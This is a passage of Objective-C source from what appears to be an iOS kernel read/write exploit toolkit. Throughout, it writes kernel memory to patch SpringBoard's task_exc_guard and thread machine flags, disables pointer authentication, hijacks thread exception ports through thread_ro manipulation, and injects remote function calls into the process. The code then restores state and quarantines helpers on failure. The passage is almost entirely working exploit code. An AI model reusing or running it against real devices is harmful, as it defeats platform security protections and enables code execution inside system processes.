        @"RC DUO RETURN exception=%u code0=0x%016llx code1=0x%016llx pc=0x%016llx x0=0x%016llx valid=%d",
        returnException.exception,
        returnException.codeCount ? returnException.code[0] : 0,
        returnException.codeCount >= 2 ? returnException.code[1] : 0,
        returnException.state.pc, returnException.state.x[0], validReturnTrap);

    BOOL pendingActive = YES;
    BOOL overlayPassed = !runOverlay;
    RCDuoThreadState phaseOriginalState = firstException.state;
    if (runOverlay && validReturnTrap && observedPID == springBoardPID) {
        overlayPassed = RCDuoRunOverlay(
            &pacSigner, targetThread, targetOriginalOptions, exceptionPort,
            &returnException, &pendingActive, progress, logger,
            &operationError);
    } else if (runOverlay && !operationError) {
        operationError = RCError(46, [NSString stringWithFormat:
            @"remote getpid preflight returned %d, expected %d",
            observedPID, springBoardPID]);
    }
    returnExceptionReplied = !pendingActive;
    if (pendingActive) {
        returnExceptionReceived = YES;
        validReturnTrap = returnException.exception == EXC_BAD_ACCESS &&
            returnException.codeCount >= 2 &&
            returnException.code[1] == UINT64_C(0x401);
        firstException.state = phaseOriginalState;
    } else {
        returnExceptionReceived = NO;
        validReturnTrap = NO;
    }

    // A second GUARD exception means the kernel rejected the modified first
    // reply. Never send the first exception's state as the reply to that
    // different exception. A normal 0x401 return trap gets the exact original
    // NO_PTRAUTH snapshot captured after the target machine flag was enabled.
    if (!pendingActive) goto cleanup;
    RCDuoThreadState restoreState = validReturnTrap ?
        firstException.state : returnException.state;
    if (validReturnTrap &&
        (!(restoreState.flags & RCArmThreadState64NoPtrauth) ||
         !restoreState.pc || restoreState.pc > kDuoUserVAMask ||
         !restoreState.sp || restoreState.sp > kDuoUserVAMask)) {
        operationError = RCError(168,
            @"final restore state was not the canonical NO_PTRAUTH snapshot");
        goto cleanup;
    }
    if (!RCWrite64(guardWordAddress, originalGuardWord, &operationError,
                   @"task_exc_guard restore")) goto cleanup;
    guardPatched = NO;
    if (!RCPrepareCrossProcessExceptionReply(
            targetThread, targetOriginalOptions, @"restore", logger,
            &operationError)) goto cleanup;
    RCLog(logger,
          @"RC DUO RESTORE fields=exact state=%@ handler=retained",
          validReturnTrap ? @"no-ptrauth-first-exception" :
                            @"second-exception-verbatim");
    if (!RCReplyException(&returnException, &restoreState, &operationError,
                          @"SpringBoard original state")) goto cleanup;
    returnExceptionReplied = YES;

    /* A rejected state reply re-delivers the 0x401 fault immediately. Keep
     * servicing the port long enough to prove that SpringBoard actually left
     * exception delivery instead of declaring success and causing a respring. */
    RCDuoExceptionMessage repeatedException = {0};
    if (RCWaitException(exceptionPort, &repeatedException, 750, NULL,
                        @"SpringBoard restore verification")) {
        returnException = repeatedException;
        returnExceptionReceived = YES;
        returnExceptionReplied = NO;
        operationError = RCError(169, [NSString stringWithFormat:
            @"final restore was rejected: exception=%u code0=0x%016llx code1=0x%016llx pc=0x%016llx",
            repeatedException.exception,
            repeatedException.codeCount ? repeatedException.code[0] : 0,
            repeatedException.codeCount >= 2 ? repeatedException.code[1] : 0,
            repeatedException.state.pc]);
        goto cleanup;
    }
    RCLog(logger, @"RC DUO RESTORE verified=1 repeat_exception=0");

    // All objects targeted by delayed models (dummy and PAC helpers included)
    // remain alive until this drain completes.  SpringBoard is already running
    // again, so an unload backlog cannot strand its oldest thread.
    if (!RCQuiesceTransport(180000, logger, &operationError,
                            @"post-target-resume")) goto cleanup;
    postTargetQuiesced = YES;

    if (!validReturnTrap) {
        operationError = RCError(61, [NSString stringWithFormat:
            @"remote dispatch did not reach 0x401: exception=%u code0=0x%016llx code1=0x%016llx",
            returnException.exception,
            returnException.codeCount ? returnException.code[0] : 0,
            returnException.codeCount >= 2 ? returnException.code[1] : 0]);
        goto cleanup;
    }
    RCLog(logger, @"RC DUO RESULT function=getpid value=%d expected=%d",
          observedPID, springBoardPID);

    if (observedPID != springBoardPID) {
        operationError = RCError(46, [NSString stringWithFormat:
            @"remote getpid returned %d, expected %d", observedPID,
            springBoardPID]);
        goto cleanup;
    }
    if (runOverlay && !overlayPassed) {
        if (!operationError)
            operationError = RCError(167, @"Duo RemoteCall overlay failed");
        goto cleanup;
    }

    // thread_set_exception_ports replaced the target's thread_ro object when
    // it installed our action. Resolve the live replacement and run the same
    // kernel API again with a null port. This lets XNU retire the action with
    // its correct ownership and PAC state. Directly writing the captured old
    // thread_ro pointer would access freed memory.
    {
        uint64_t liveTargetTro = 0, liveDummyTro = 0;
        uint64_t liveOwner = 0, liveProc = 0, liveTask = 0;
        uint64_t liveActions = 0;
        if (!RCReadPointer(targetThread + o->thread_t_tro,
                           &liveTargetTro, &operationError,
                           @"live target thread_ro for handler clear") ||
            !RCReadPointer(dummyThread + o->thread_t_tro,
                           &liveDummyTro, &operationError,
                           @"live dummy thread_ro for handler clear") ||
            !RCReadPointer(liveTargetTro + o->thread_ro_owner,
                           &liveOwner, &operationError,
                           @"live thread_ro owner") ||
            !RCReadPointer(liveTargetTro + o->thread_ro_proc,
                           &liveProc, &operationError,
                           @"live thread_ro proc") ||
            !RCReadPointer(liveTargetTro + o->thread_ro_task,
                           &liveTask, &operationError,
                           @"live thread_ro task") ||
            !RCRead64(liveTargetTro + o->thread_ro_exc_actions,
                      &liveActions, &operationError,
                      @"live thread_ro exception actions") ||
            liveOwner != targetThread || liveProc != targetProc ||
            liveTask != targetTask) {
            if (!operationError) operationError = RCError(170,
                @"live target thread_ro did not match before handler clear");
            goto cleanup;
        }

        if (liveActions != 0) {
            BOOL clearMayHaveChangedActions = NO;
            BOOL clearDummyMutexSafe = YES;
            if (!RCSetExceptionPortWithTRODance(
                    selfTask, targetTask, targetThread, liveTargetTro,
                    targetCtid, dummyThreadMach, dummyThread, liveDummyTro,
                    masks, MACH_PORT_NULL,
                    EXCEPTION_STATE | MACH_EXCEPTION_CODES,
                    ARM_THREAD_STATE64, NULL,
                    &clearMayHaveChangedActions, &clearDummyMutexSafe, NULL,
                    logger, &operationError)) {
                if (!clearDummyMutexSafe) dummyMutexSafe = NO;
                goto cleanup;
            }
            if (!clearDummyMutexSafe) {
                dummyMutexSafe = NO;
                operationError = RCError(170,
                    @"handler-clear dummy mutex was not released");
                goto cleanup;
            }
            if (!RCQuiesceTransport(180000, logger, &operationError,
                                    @"post-handler-clear")) goto cleanup;
        }

        uint64_t clearedTro = 0, clearedOwner = 0;
        uint64_t clearedProc = 0, clearedTask = 0, clearedActions = 0;
        if (!RCReadPointer(targetThread + o->thread_t_tro,
                           &clearedTro, &operationError,
                           @"cleared target thread_ro") ||
            !RCReadPointer(clearedTro + o->thread_ro_owner,
                           &clearedOwner, &operationError,
                           @"cleared thread_ro owner") ||
            !RCReadPointer(clearedTro + o->thread_ro_proc,
                           &clearedProc, &operationError,
                           @"cleared thread_ro proc") ||
            !RCReadPointer(clearedTro + o->thread_ro_task,
                           &clearedTask, &operationError,
                           @"cleared thread_ro task") ||
            !RCRead64(clearedTro + o->thread_ro_exc_actions,
                      &clearedActions, &operationError,
                      @"cleared thread_ro exception actions") ||
            clearedOwner != targetThread || clearedProc != targetProc ||
            clearedTask != targetTask) {
            if (!operationError) operationError = RCError(170,
                @"target thread_ro did not match after handler clear");
            goto cleanup;
        }

        BOOL clearedActionPorts = NO;
        if (!RCExceptionActionPortsAreClear(
                clearedActions, masks, o->exception_action_size,
                &clearedActionPorts, &operationError,
                @"cleared target exception actions") ||
            !clearedActionPorts) {
            if (!operationError) operationError = RCError(170,
                @"target exception-action ports did not clear through XNU");
            goto cleanup;
        }

        uint64_t restoredMachineFlags = inheritedStaleActions ?
            targetOriginalMachineFlagsWord &
                ~(uint64_t)RCArmMachineThreadDisableUserJOP :
            targetOriginalMachineFlagsWord;
        uint64_t machineFlagsReadback = 0;
        if (!RCWrite64(targetThread + o->thread_machine_flags,
                       restoredMachineFlags, &operationError,
                       @"target machine flags restore") ||
            !RCRead64(targetThread + o->thread_machine_flags,
                      &machineFlagsReadback, &operationError,
                      @"target machine flags restore readback") ||
            machineFlagsReadback != restoredMachineFlags) {
            if (!operationError) operationError = RCError(170,
                @"target machine flags did not restore");
            goto cleanup;
        }
        targetNoPtrauthEnabled = NO;
        actionsMayBeInstalled = NO;
        RCLog(logger,
            @"RC DUO HANDLER cleared=1 tro=0x%016llx actions=0x%016llx selected_ports=0 machine_flags=0x%016llx",
            clearedTro, clearedActions, restoredMachineFlags);
    }

    if (remotePID) *remotePID = observedPID;
    RCLog(logger,
        @"RC DUO PASS function=%@ pid=%d thread=0x%016llx restore=state,fields,task-guard,machine-flags handler=cleared",
        runOverlay ? @"remote-call" : @"getpid", observedPID,
        targetThread);
    success = YES;

cleanup:
    if (readSessionOpen) {
        NSError *sessionError = nil;
        if (RCReadSessionEnd(&sessionError,
                             @"remote-call cleanup")) {
            readSessionOpen = NO;
        } else if (!operationError) {
            operationError = sessionError;
        }
    }
    if (gRCDuoWorkerIO && gRCDuoWorkerIO->postWakeScriptSequence &&
        !postWakeRestored) {
        NSError *restoreError = nil;
        if (RCDuoWorkerIOTRORestore(gRCDuoWorkerIO, &restoreError)) {
            postWakeRestored = YES;
            injectionPatched = NO;
            guardFieldsPatched = NO;
        } else if (!operationError) {
            operationError = restoreError;
        }
    }
    targetParked =
        (firstExceptionReceived && !firstExceptionReplied) ||
        (returnExceptionReceived && !returnExceptionReplied);
    // Once AST has been issued, an absent trap is not recoverable through the
    // slow carrier: the target may consume the bit while a read is in flight.
    // If a trap did arrive, the kernel-provided state below is the recovery.
    if (injectionPatched && !targetParked) {
        gRCDuoWorkerIOQuarantined = YES;
        RCLog(logger,
            @"RC DUO CLEANUP target_quarantined=1 reason=not-parked ast_armed=1 reboot_required=1");
    }

    if (!injectionPatched && guardFieldsPatched &&
        (targetParked || !actionsMayBeInstalled)) {
        BOOL fieldsRestored =
            RCWrite64(machInfoAddress, originalMachInfo, NULL,
                      @"cleanup mach_exc info") &&
            RCWrite64(codeAddress, originalCode, NULL,
                      @"cleanup mach_exc code");
        if (fieldsRestored) guardFieldsPatched = NO;
    }
    if (!injectionPatched && guardPatched &&
        (targetParked || !actionsMayBeInstalled) &&
        !(firstExceptionReceived && !firstExceptionReplied &&
          !returnExceptionReceived)) {
        if (RCWrite64(guardWordAddress, originalGuardWord, NULL,
                      @"cleanup task_exc_guard")) {
            guardPatched = NO;
            RCLog(logger, @"RC DUO CLEANUP guard_restored=1 exact_store=1");
        } else {
            RCLog(logger,
                  @"RC DUO CLEANUP guard_restore_failed=1 reboot_required=1");
        }
    }

    // A failed null-port rotation can leave the target referring to our port.
    // Keep this process, port, worker, and socket alive. Exiting would turn the
    // target action into a dead port while SpringBoard still owns it.
    if (actionsMayBeInstalled) {
        gRCDuoWorkerIOQuarantined = YES;
        RCLog(logger,
              @"RC DUO CLEANUP target_handler_retained=1 reason=threads-ro-rotated reboot_required=1");
    }
    if (!success && firstExceptionReceived && !firstExceptionReplied) {
        NSError *replyError = nil;
        if (!RCPrepareCrossProcessExceptionReply(
                targetThread, targetOriginalOptions, @"failure-first",
                logger, &replyError) ||
            !RCReplyException(&firstException, &firstException.state,
                              &replyError, @"failure restore")) {
            RCLog(logger, @"RC DUO CLEANUP reply_failed=%@",
                  replyError.localizedDescription ?: @"unknown");
        } else {
            firstExceptionReplied = YES;
            targetParked = NO;
        }
    }
    if (!success && returnExceptionReceived && !returnExceptionReplied) {
        NSError *replyError = nil;
        const RCDuoThreadState *failureState =
            (targetNoPtrauthEnabled && firstExceptionReceived &&
             (firstException.state.flags &
              RCArmThreadState64NoPtrauth)) ?
                &firstException.state : &returnException.state;
        if (RCPrepareCrossProcessExceptionReply(
                targetThread, targetOriginalOptions, @"failure-return",
                logger, &replyError) &&
            RCReplyException(&returnException, failureState,
                             &replyError, @"return failure restore")) {
            returnExceptionReplied = YES;
            targetParked = NO;
            RCLog(logger,
                @"RC DUO CLEANUP return_restored=%@",
                failureState == &firstException.state ?
                    @"no-ptrauth-original" : @"delivered-state");
        } else {
            RCLog(logger, @"RC DUO CLEANUP return_reply_failed=%@",
                  replyError.localizedDescription ?: @"unknown");
        }
    }
    if (!injectionPatched && guardPatched && !targetParked) {
        if (RCWrite64(guardWordAddress, originalGuardWord, NULL,
                      @"post-reply cleanup task_exc_guard")) {
            guardPatched = NO;
            RCLog(logger, @"RC DUO CLEANUP guard_restored=1 exact_store=1");
        } else {
            RCLog(logger,
                  @"RC DUO CLEANUP guard_restore_failed=1 reboot_required=1");
        }
    }
    if (pacSigner.optionsMarked && !targetParked) {
        if (RCWrite64(pacSigner.kernelThread + o->thread_options,
                      pacSigner.originalOptions, NULL,
                      @"cleanup PAC helper options")) {
            pacSigner.optionsMarked = NO;
        }
    }

    BOOL helperReleaseSafe = postTargetQuiesced;
    if (!targetParked && !helperReleaseSafe &&
        (MACH_PORT_VALID(dummyThreadMach) ||
         MACH_PORT_VALID(pacSigner.thread))) {
        helperReleaseSafe = RCQuiesceTransport(
            180000, logger, NULL, @"cleanup-helpers");
    }
    if (MACH_PORT_VALID(selfThreadMach)) {
        mach_port_deallocate(mach_task_self(), selfThreadMach);
    }
    if (MACH_PORT_VALID(dummyThreadMach)) {
        if (dummyMutexSafe && helperReleaseSafe) {
            thread_terminate(dummyThreadMach);
            mach_port_deallocate(mach_task_self(), dummyThreadMach);
        } else {
            gRCDuoWorkerIOQuarantined = YES;
            RCLog(logger,
                @"RC DUO CLEANUP dummy_quarantined=1 reason=mutex-or-unload-unproven reboot_required=1");
        }
    }
    if (MACH_PORT_VALID(pacSigner.thread)) {
        if (helperReleaseSafe && !pacSigner.optionsMarked) {
            RCDestroyPACSigner(&pacSigner);
        } else {
            gRCDuoWorkerIOQuarantined = YES;
            RCLog(logger,
                  @"RC DUO CLEANUP pac_signer_quarantined=1 reboot_required=1");
        }
    }
    if (!actionsMayBeInstalled) RCDestroyPort(exceptionPort);
    if (!success && error) {
        *error = operationError ?: RCError(99, @"Duo RemoteCall failed");
    }
    if (!success) {
        RCLog(logger, @"RC DUO FAIL error=%@",
              operationError.localizedDescription ?: @"unknown");
    }
    return success;
}

BOOL krw_duo_remote_call(void (^progress)(NSInteger),
                         krw_log_block_t logger, NSError **error) {
    return RCRunDuoRemoteCall(YES, progress, NULL, logger, error);
}

BOOL krw_duo_getpid(pid_t *remotePID,
                    krw_log_block_t logger, NSError **error) {
    if (!remotePID) {
        if (error) *error = RCError(2, @"getpid test requires an output PID");
        return NO;
    }
    *remotePID = -1;
    return RCRunDuoRemoteCall(NO, nil, remotePID, logger, error);
}
